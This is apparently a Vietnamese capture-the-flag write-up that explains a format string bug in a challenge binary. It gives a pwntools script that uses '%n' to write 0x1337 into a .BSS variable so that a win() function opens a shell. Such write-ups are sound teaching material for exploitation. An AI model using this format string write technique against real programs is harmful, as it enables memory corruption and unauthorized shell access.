# Phân tích code 
<img width="857" height="292" alt="image" src="https://github.com/user-attachments/assets/175a37ef-b5da-4064-a299-4ce92573e3c2" />

Chương trình có lỗ hổng *format string* tại lệnh `printf` nhận tham số đầu là biến s do người dùng nhập.

Bên cạnh đó có hàm `win` tạo shell khi điều kiện biến key == 0x1337.

## Mitigation
<img width="797" height="266" alt="image" src="https://github.com/user-attachments/assets/ba339f5b-00ab-4bf0-ba97-3ecb0d306670" />

Không có PIE nên địa chỉ bianry tĩnh. Có thể truy cập các địa chỉ không cần leak binary base.

<img width="1106" height="220" alt="image" src="https://github.com/user-attachments/assets/babeb6bd-9575-45e5-8e5d-2c6b6accbf6e" />

Biến key nằm ở phân vùng .BSS. Vì binary tĩnh nên có thể nhập địa chỉ key vào Stack rồi dùng *format string* ghi đè giá trị 0x1337 vào.

payload:

    payload=f'%{0x1337}c%8$n'.encode()    //padding giá trị 0x1337 vào
    payload=payload.ljust(16,b'A')       
    payload+=p64(exe.sym['key'])          //địa chỉ key

Sau đó biến key sẽ thảo điều kiên và gọi `win()` tạo shell.

<img width="931" height="245" alt="image" src="https://github.com/user-attachments/assets/905d2382-35e7-47fd-b583-080c85dd74e4" />

# Script python

    #!/usr/bin/env python3
    from pwn import *
    context.binary=exe=ELF('./chall',checksec=False)
    p=process(exe.path)
    
    payload=f'%{0x1337}c%8$n'.encode()    
    payload=payload.ljust(16,b'A')
    payload+=p64(exe.sym['key'])
    
    p.sendlineafter(b'your name?',payload)
    
    p.interactive()
